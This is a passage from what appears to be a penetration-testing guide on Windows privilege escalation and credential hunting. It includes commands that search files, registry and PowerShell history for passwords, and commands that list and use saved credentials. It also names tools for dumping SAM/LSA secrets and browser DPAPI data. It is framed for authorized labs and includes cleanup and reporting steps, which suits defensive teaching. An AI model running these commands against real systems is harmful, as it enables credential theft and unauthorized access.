1. Collect exact OS build, revision, architecture, and installed hotfixes (`systeminfo`, `Get-HotFix`, `wmic qfe`, registry `UBR`).
2. Translate `systeminfo` output offline with `wesng` (`python3 wes.py systeminfo.txt -o findings.csv`) or `windows-exploit-suggester`.
3. Verify whether the listed KB is actually missing and whether the target build is supported by a reliable exploit; check public advisories and lab reproduction.
4. Prefer non-kernel misconfigurations and credential/token abuse; kernel exploits are a last resort due to crash risk, AV/EDR, and operational impact.
5. Test on a cloned snapshot matching build/patch level. Never run unverified kernel PoCs on production.

Examples of historically important Windows vulnerabilities often referenced in authorized training (all require patch-level verification): **MS17-010 EternalBlue** (SMBv1), **CVE-2019-0708 BlueKeep** (RDP), **CVE-2020-1472 Zerologon** (Netlogon/DC), **CVE-2021-34527 PrintNightmare** (Print Spooler), **CVE-2021-36934 SeriousSAM/HiveNightmare** (SAM read), **CVE-2022-30190 Follina** (MSDT), **CVE-2023-23397 Outlook EoP**, and Win32k/AFD kernel LPEs such as **CVE-2021-1732**, **CVE-2022-21882**, and **CVE-2023-21768**. These are examples, not a checklist of “try every exploit”; modern patched systems should not be assumed vulnerable based on a blog post.

```bash
# Offline patch correlation on attacker machine
python3 wes.py --update
python3 wes.py systeminfo.txt -o wes_findings.csv
# Metasploit candidate suggestion from an established session
msfconsole -q -x 'use post/multi/recon/local_exploit_suggester; set SESSION 1; run; exit'
```

---

## 14. Credential Hunting on Windows

### Local File & Registry Searches

```cmd
:: Common files containing passwords or connection strings
findstr /spin /c:"password" /c:"passwd" /c:"pwd" /c:"apikey" /c:"secret" ^
  C:\Windows\Panther\* C:\Windows\System32\Sysprep\* C:\ProgramData\* C:\Users\* 2>nul

:: Unattended / sysprep files
type C:\Windows\Panther\unattend.xml 2>nul
type C:\Windows\Panther\Unattend\unattend.xml 2>nul
type C:\Windows\System32\Sysprep\sysprep.xml 2>nul
type C:\Windows\System32\Sysprep\sysprep.inf 2>nul

:: Registry searches
reg query HKLM /f password /t REG_SZ /s
reg query HKCU /f password /t REG_SZ /s
reg query HKLM /f pass /t REG_SZ /s
```

```powershell
# PowerShell history, configs, and common credential locations
Get-Content "$env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt" -ErrorAction SilentlyContinue
Get-ChildItem -Recurse -Force -ErrorAction SilentlyContinue `
  C:\Users,C:\ProgramData,C:\inetpub,C:\Windows\Temp |
  Select-String -Pattern 'password|passwd|pwd|secret|api[_-]?key|token|connectionString' -List
```

### Credential Manager, Saved RDP, Browser, GPP & LAPS

```cmd
:: Credential Manager entries and saved runas credentials
cmdkey /list
vaultcmd /listcreds:"Windows Credentials" /all
reg query "HKCU\Software\Microsoft\Terminal Server Client\Servers" /s
reg query "HKCU\Software\SimonTatham\PuTTY\Sessions" /s
reg query "HKCU\Software\Microsoft\FTP\Accounts" /s

:: Saved runas credential execution (interactive on target console)
runas /savecred /user:.\localadmin "cmd /c whoami"
```

- **Group Policy Preferences (`cpassword`)** in SYSVOL: use `Get-GPPPassword.py` with domain credentials or `gpp-decrypt` for a recovered `cpassword`. Microsoft patched the key disclosure years ago, but old XML can still exist; passwords should have been rotated.
- **LAPS (legacy)** stores local admin password in `ms-Mcs-AdmPwd`; read requires delegated permission. **Windows LAPS** uses `msLAPS-*` attributes and `Get-LapsADPassword -Identity <computer> -AsPlainText` with appropriate rights. Check `Get-AdComputer`/LDAP attributes and ACLs in Chapter 09/10.
- **Browser/DPAPI:** Chrome/Edge `Login Data`, `Cookies`, `Local State`; Firefox `logins.json`, `key4.db`, `cookies.sqlite`. Decryption requires user DPAPI master key (or SYSTEM context); use `SharpDPAPI`/`SharpChrome`/`DonPAPI`/`lazagne` in authorized labs. DPAPI domain backup keys are covered in Chapter 07.
- **SCCM / IIS / SQL:** `web.config`/`applicationHost.config`, `connectionStrings`, `unattend` files, service account passwords, `sysdm.cpl` autologon, `IIS` app pool identities.

---

## 15. AD-Joined Host Escalation & Domain Context

Once you have local admin/SYSTEM on a domain-joined host, pivot from “host privileged” to **domain intelligence**:

- Dump SAM/LSA secrets (`impacket-secretsdump`, Mimikatz, `nxc smb --sam --lsa`) to recover local accounts, cached domain credentials, and service passwords; be aware Credential Guard/PPL prevent LSASS extraction.
- Check current user/group memberships, SPNs, Kerberos tickets (`klist`), local admin rights on other hosts, and domain trusts.
- Run BloodHound collection (`SharpHound.exe -c All`) or use existing domain credentials to map attack paths (Chapter 09).
- Look for Tor/OpenSSH keys, RDP saved sessions, local admin password reuse, DPAPI credentials, and SSH/SMB configs.
- If the host is a server with high-value roles (SQL, IIS, Exchange, ADCS, file server), collect role-specific credentials and configuration in scope rather than migrating everything.

**Cloud/AD context:** don’t forget Azure AD/Entra ID joins, Intune management extensions, PowerShell profiles, `AzureRm`/`Az` tokens, Microsoft Graph tokens, and cloud CLI credential files; Chapter 14 covers cloud/hybrid red teaming.

---

## 16. Windows PrivEsc Lab Plan & Reporting Checklist

1. Build two lab VMs: unpatched Windows 10/11 client and Windows Server 2016/2019/2022 with deliberately weak service/ACL/token settings. Snapshot before each test.
2. Enumerate using native commands only first; write down every candidate; then compare with WinPEAS/Seatbelt/PrivescCheck and explain each finding manually.
3. Exploit in order of least destructive/lowest noise: misconfigured ACL → weak service/task → credentials → token impersonation → UAC → kernel. Restore snapshot between tests.
4. Verify which telemetry each step generated (Event IDs, Sysmon, Defender, EDR) and whether the action required admin/SYSTEM context.
5. Clean up: restore service `binPath`, remove created tasks/users/files/registry keys, stop listeners/processes, clear test credentials, restore snapshots.
6. Report root cause, exact reproduction, privilege gained, affected asset, evidence, risk, remediation, and detection guidance. Never claim SYSTEM/Admin without proof.

---

## References

- Microsoft Learn — [Privilege Constants (`winnt.h`)](https://learn.microsoft.com/en-us/windows/win32/secauthz/privilege-constants)
- Microsoft Learn — [Sysinternals `AccessChk`](https://learn.microsoft.com/en-us/sysinternals/downloads/accesschk)
- MITRE ATT&CK — [T1548: Abuse Elevation Control Mechanism](https://attack.mitre.org/techniques/T1548/) & [T1574: Hijack Execution Flow](https://attack.mitre.org/techniques/T1574/)
- Microsoft Learn — [How User Account Control Works](https://learn.microsoft.com/en-us/windows/security/identity-protection/user-account-control/how-user-account-control-works)
- Microsoft Learn — [Access Tokens](https://learn.microsoft.com/en-us/windows/win32/secauthz/access-tokens) and [Access Control](https://learn.microsoft.com/en-us/windows/win32/secauthz/access-control)
- Microsoft Learn — [Windows LAPS Overview](https://learn.microsoft.com/en-us/windows-server/identity/laps/laps-overview)
- PEASS-ng — [WinPEAS / LinPEAS](https://github.com/peass-ng/PEASS-ng)
- GhostPack — [SharpUp](https://github.com/GhostPack/SharpUp) and [Seatbelt](https://github.com/GhostPack/Seatbelt)
- `PrivescCheck` — [itm4n/PrivescCheck](https://github.com/itm4n/PrivescCheck)
- Potato-family references — [GodPotato](https://github.com/BeichenDream/GodPotato), [PrintSpoofer](https://github.com/itm4n/PrintSpoofer), [JuicyPotato](https://github.com/ohpe/juicy-potato)
- `wesng` — [Windows Exploit Suggester Next Generation](https://github.com/bitsadmin/wesng)
- `UACME` — [UAC bypass research catalog](https://github.com/hfiref0x/UACME)
- LOLDrivers — [Vulnerable Driver Catalog](https://www.loldrivers.io/)
